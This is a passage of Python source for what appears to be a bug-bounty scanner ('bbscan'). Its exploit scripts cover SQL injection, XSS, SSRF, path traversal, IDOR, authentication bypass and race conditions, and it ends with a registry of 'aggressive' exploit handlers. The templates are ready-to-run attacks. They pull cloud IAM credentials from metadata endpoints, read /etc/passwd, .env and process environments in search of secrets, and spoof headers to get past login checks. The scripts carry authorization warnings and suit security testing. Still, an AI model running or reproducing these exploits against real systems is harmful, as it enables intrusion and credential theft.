        params = parse_qs(parsed.query, keep_blank_values=True)
        params[PARAM] = [PAYLOAD]
        exploit_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
        print(f"[*] Request: GET {{exploit_url}}")
        resp = requests.get(exploit_url, headers=HEADERS, verify=False)
    else:
        import json
        data = json.dumps({{PARAM: PAYLOAD}})
        hdrs = {{**HEADERS, "Content-Type": "application/json"}}
        print(f"[*] Request: {{METHOD}} {{TARGET_URL}}")
        print(f"[*] Body: {{data}}")
        resp = requests.request(METHOD, TARGET_URL, data=data, headers=hdrs, verify=False)

    print(f"[*] Status: {{resp.status_code}}")
    print(f"[*] Response Length: {{len(resp.text)}} bytes")
    print()
    print("[*] Response Body:")
    print(resp.text[:2000])

    if resp.status_code == 200:
        print()
        print("[+] VULNERABLE - SQL Injection confirmed")
    else:
        print()
        print("[-] Unexpected status code - manual verification needed")

if __name__ == "__main__":
    exploit()
''',

        "xss": f'''#!/usr/bin/env python3
"""
Cross-Site Scripting (XSS) Proof of Concept
Target: {target_url}
Parameter: {param}
Method: {method}
Description: {description or "Reflected XSS vulnerability"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

TARGET_URL = "{target_url}"
PARAM = "{param}"
METHOD = "{method}"
HEADERS = {header_str}
PAYLOAD = """{payload or '<script>alert(document.domain)</script>'}"""

def exploit():
    print(f"[*] Testing XSS on {{TARGET_URL}}")
    print(f"[*] Parameter: {{PARAM}}")
    print(f"[*] Payload: {{PAYLOAD}}")
    print()

    if METHOD.upper() == "GET":
        parsed = urlparse(TARGET_URL)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[PARAM] = [PAYLOAD]
        poc_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
        print(f"[+] PoC URL (open in browser):")
        print(f"    {{poc_url}}")
        print()
        resp = requests.get(poc_url, headers=HEADERS, verify=False)
    else:
        import json
        data = json.dumps({{PARAM: PAYLOAD}})
        hdrs = {{**HEADERS, "Content-Type": "application/json"}}
        resp = requests.request(METHOD, TARGET_URL, data=data, headers=hdrs, verify=False)

    print(f"[*] Status: {{resp.status_code}}")

    if PAYLOAD in resp.text:
        print("[+] VULNERABLE - Payload reflected unescaped in response!")
        # Show context around the reflected payload
        idx = resp.text.find(PAYLOAD)
        start = max(0, idx - 100)
        end = min(len(resp.text), idx + len(PAYLOAD) + 100)
        print(f"[*] Reflection context:")
        print(f"    ...{{resp.text[start:end]}}...")
    else:
        print("[-] Payload not found in response - may be encoded or filtered")

if __name__ == "__main__":
    exploit()
''',

        "ssrf": f'''#!/usr/bin/env python3
"""
Server-Side Request Forgery (SSRF) Proof of Concept
Target: {target_url}
Parameter: {param}
Method: {method}
Description: {description or "SSRF vulnerability allowing access to internal resources"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests

TARGET_URL = "{target_url}"
PARAM = "{param}"
METHOD = "{method}"
HEADERS = {header_str}

# Internal targets to access via SSRF
SSRF_TARGETS = [
    ("AWS Metadata", "http://169.254.169.254/latest/meta-data/"),
    ("AWS IAM Creds", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
    ("GCP Metadata", "http://metadata.google.internal/computeMetadata/v1/"),
    ("Localhost", "http://127.0.0.1/"),
    ("/etc/passwd", "file:///etc/passwd"),
]

def exploit():
    print(f"[*] Testing SSRF on {{TARGET_URL}}")
    print(f"[*] Parameter: {{PARAM}}")
    print()

    for name, ssrf_url in SSRF_TARGETS:
        print(f"[*] Trying: {{name}} ({{ssrf_url}})")

        if METHOD.upper() == "GET":
            from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
            parsed = urlparse(TARGET_URL)
            params = parse_qs(parsed.query, keep_blank_values=True)
            params[PARAM] = [ssrf_url]
            exploit_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
            resp = requests.get(exploit_url, headers=HEADERS, verify=False, timeout=10)
        else:
            import json
            data = json.dumps({{PARAM: ssrf_url}})
            hdrs = {{**HEADERS, "Content-Type": "application/json"}}
            resp = requests.request(METHOD, TARGET_URL, data=data, headers=hdrs, verify=False, timeout=10)

        if resp.status_code == 200 and len(resp.text) > 0:
            print(f"    [+] Response ({{len(resp.text)}} bytes): {{resp.text[:500]}}")
        else:
            print(f"    [-] Status {{resp.status_code}}")
        print()

if __name__ == "__main__":
    exploit()
''',

        "path_traversal": f'''#!/usr/bin/env python3
"""
Path Traversal Proof of Concept
Target: {target_url}
Parameter: {param}
Method: {method}
Description: {description or "Path traversal vulnerability allowing arbitrary file read"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

TARGET_URL = "{target_url}"
PARAM = "{param}"
METHOD = "{method}"
HEADERS = {header_str}
PAYLOAD = """{payload or "../../../../../etc/passwd"}"""

TRAVERSAL_PAYLOADS = [
    ("etc/passwd", "../../../etc/passwd"),
    ("etc/passwd (deep)", "../../../../../../etc/passwd"),
    ("etc/passwd (encoded)", "..%2f..%2f..%2fetc%2fpasswd"),
    ("etc/passwd (double-encoded)", "..%252f..%252f..%252fetc%252fpasswd"),
    (".env", "../../../.env"),
    ("proc/self/environ", "../../../proc/self/environ"),
]

def exploit():
    print(f"[*] Testing Path Traversal on {{TARGET_URL}}")
    print(f"[*] Parameter: {{PARAM}}")
    print()

    for name, payload in TRAVERSAL_PAYLOADS:
        print(f"[*] Trying: {{name}} ({{payload}})")

        if METHOD.upper() == "GET":
            parsed = urlparse(TARGET_URL)
            params = parse_qs(parsed.query, keep_blank_values=True)
            params[PARAM] = [payload]
            exploit_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
            resp = requests.get(exploit_url, headers=HEADERS, verify=False)
        else:
            import json
            data = json.dumps({{PARAM: payload}})
            hdrs = {{**HEADERS, "Content-Type": "application/json"}}
            resp = requests.request(METHOD, TARGET_URL, data=data, headers=hdrs, verify=False)

        if resp.status_code == 200:
            indicators = ["root:", "daemon:", "PATH=", "DB_PASSWORD", "SECRET_KEY"]
            for ind in indicators:
                if ind in resp.text:
                    print(f"    [+] VULNERABLE! Found '{{ind}}' in response")
                    print(f"    [*] Content preview: {{resp.text[:500]}}")
                    break
            else:
                print(f"    [-] 200 OK but no known indicators found")
        else:
            print(f"    [-] Status {{resp.status_code}}")
        print()

if __name__ == "__main__":
    exploit()
''',

        "idor": f'''#!/usr/bin/env python3
"""
Insecure Direct Object Reference (IDOR) Proof of Concept
Target: {target_url}
Method: {method}
Description: {description or "IDOR vulnerability allowing access to other users' data"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests

TARGET_URL = "{target_url}"  # Use {{ID}} as placeholder
METHOD = "{method}"
HEADERS = {header_str}
ID_RANGE = range(1, 11)

def exploit():
    print(f"[*] Testing IDOR on {{TARGET_URL}}")
    print(f"[*] Testing IDs: {{list(ID_RANGE)}}")
    print()

    accessible = []
    for resource_id in ID_RANGE:
        test_url = TARGET_URL.replace("{{ID}}", str(resource_id)).replace("{{id}}", str(resource_id))
        try:
            resp = requests.request(METHOD, test_url, headers=HEADERS, verify=False, timeout=10)
            if resp.status_code == 200:
                accessible.append(resource_id)
                print(f"    [+] ID {{resource_id}}: ACCESSIBLE ({{len(resp.text)}} bytes)")
                print(f"        Preview: {{resp.text[:200]}}")
            elif resp.status_code in (401, 403):
                print(f"    [-] ID {{resource_id}}: DENIED ({{resp.status_code}})")
            elif resp.status_code == 404:
                print(f"    [ ] ID {{resource_id}}: NOT FOUND")
            else:
                print(f"    [?] ID {{resource_id}}: Status {{resp.status_code}}")
        except Exception as e:
            print(f"    [!] ID {{resource_id}}: Error - {{e}}")

    print()
    print(f"[*] Summary: {{len(accessible)}}/{{len(list(ID_RANGE))}} IDs accessible")
    if len(accessible) > 1:
        print("[+] VULNERABLE - Multiple resources accessible (likely IDOR)")

if __name__ == "__main__":
    exploit()
''',

        "auth_bypass": f'''#!/usr/bin/env python3
"""
Authentication Bypass Proof of Concept
Target: {target_url}
Method: {method}
Description: {description or "Authentication bypass vulnerability"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests
from urllib.parse import urlparse

TARGET_URL = "{target_url}"
METHOD = "{method}"
BODY = """{body if isinstance(body, str) and body else ""}"""

BYPASS_TECHNIQUES = [
    ("No auth headers", {{}}, {{}}),
    ("Empty Bearer", {{"Authorization": "Bearer "}}, {{}}),
    ("X-Forwarded-For localhost", {{"X-Forwarded-For": "127.0.0.1"}}, {{}}),
    ("X-Original-URL", {{"X-Original-URL": urlparse(TARGET_URL).path}}, {{}}),
    ("X-Custom-IP-Authorization", {{"X-Custom-IP-Authorization": "127.0.0.1"}}, {{}}),
]

def exploit():
    print(f"[*] Testing Auth Bypass on {{TARGET_URL}}")
    print()

    for name, headers, cookies in BYPASS_TECHNIQUES:
        print(f"[*] Trying: {{name}}")
        try:
            resp = requests.request(
                METHOD, TARGET_URL,
                headers=headers, cookies=cookies,
                data=BODY if BODY else None,
                verify=False, timeout=10,
            )
            if resp.status_code == 200:
                print(f"    [+] SUCCESS! Status 200 ({{len(resp.text)}} bytes)")
                print(f"    [*] Preview: {{resp.text[:200]}}")
            else:
                print(f"    [-] Status {{resp.status_code}}")
        except Exception as e:
            print(f"    [!] Error: {{e}}")
        print()

if __name__ == "__main__":
    exploit()
''',

        "race_condition": f'''#!/usr/bin/env python3
"""
Race Condition Proof of Concept
Target: {target_url}
Method: {method}
Description: {description or "Race condition vulnerability"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests
import concurrent.futures
import json

TARGET_URL = "{target_url}"
METHOD = "{method}"
HEADERS = {header_str}
BODY = """{payload or ""}"""
CONCURRENT = 10

def make_request(i):
    try:
        resp = requests.request(
            METHOD, TARGET_URL,
            headers={{**HEADERS, "Content-Type": "application/json"}} if BODY else HEADERS,
            data=BODY if BODY else None,
            verify=False, timeout=30,
        )
        return i, resp.status_code, len(resp.text), resp.text[:200]
    except Exception as e:
        return i, 0, 0, str(e)

def exploit():
    print(f"[*] Testing Race Condition on {{TARGET_URL}}")
    print(f"[*] Sending {{CONCURRENT}} concurrent requests...")
    print()

    with concurrent.futures.ThreadPoolExecutor(max_workers=CONCURRENT) as executor:
        futures = [executor.submit(make_request, i) for i in range(CONCURRENT)]
        results = [f.result() for f in concurrent.futures.as_completed(futures)]

    results.sort(key=lambda x: x[0])
    successes = sum(1 for r in results if r[1] == 200)
    unique_lengths = len(set(r[2] for r in results if r[1] == 200))

    for i, status, length, preview in results:
        print(f"    Request {{i}}: status={{status}} length={{length}}")

    print()
    print(f"[*] {{successes}}/{{CONCURRENT}} succeeded, {{unique_lengths}} unique response lengths")
    if successes > 1 and unique_lengths > 1:
        print("[+] VULNERABLE - Race condition likely (multiple successes with different responses)")

if __name__ == "__main__":
    exploit()
''',
    }

    poc_script = poc_templates.get(vuln_type, "")
    if not poc_script:
        # Generic template for unknown types
        poc_script = f'''#!/usr/bin/env python3
"""
Vulnerability Proof of Concept
Type: {vuln_type}
Target: {target_url}
Parameter: {param}
Description: {description}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests

TARGET_URL = "{target_url}"
PARAM = "{param}"
PAYLOAD = """{payload}"""
METHOD = "{method}"
HEADERS = {header_str}

def exploit():
    print(f"[*] Testing {{TARGET_URL}}")
    print(f"[*] Type: {vuln_type}")
    print(f"[*] Parameter: {{PARAM}}")
    print(f"[*] Payload: {{PAYLOAD}}")

    if METHOD.upper() == "GET":
        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        parsed = urlparse(TARGET_URL)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[PARAM] = [PAYLOAD]
        url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
        resp = requests.get(url, headers=HEADERS, verify=False)
    else:
        import json
        data = json.dumps({{PARAM: PAYLOAD}})
        hdrs = {{**HEADERS, "Content-Type": "application/json"}}
        resp = requests.request(METHOD, TARGET_URL, data=data, headers=hdrs, verify=False)

    print(f"[*] Status: {{resp.status_code}}")
    print(f"[*] Response: {{resp.text[:1000]}}")

if __name__ == "__main__":
    exploit()
'''

    return {
        "confirmed": True,
        "severity": "INFO",
        "proof": f"PoC script generated for {vuln_type} vulnerability at {target_url}",
        "extracted_data": {
            "poc_script": poc_script,
            "vuln_type": vuln_type,
            "target": target_url,
            "usage": "Save the script to a .py file and run with: python3 poc_<vuln_type>.py",
            "evidence": evidence,
        },
    }


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------

AGGRESSIVE_TOOL_HANDLERS = {
    "exploit_sqli": exploit_sqli,
    "exploit_xss": exploit_xss,
    "exploit_ssrf_read": exploit_ssrf_read,
    "exploit_path_traversal": exploit_path_traversal,
    "exploit_idor_data": exploit_idor_data,
    "exploit_auth_bypass": exploit_auth_bypass,
    "generate_poc": generate_poc,
}
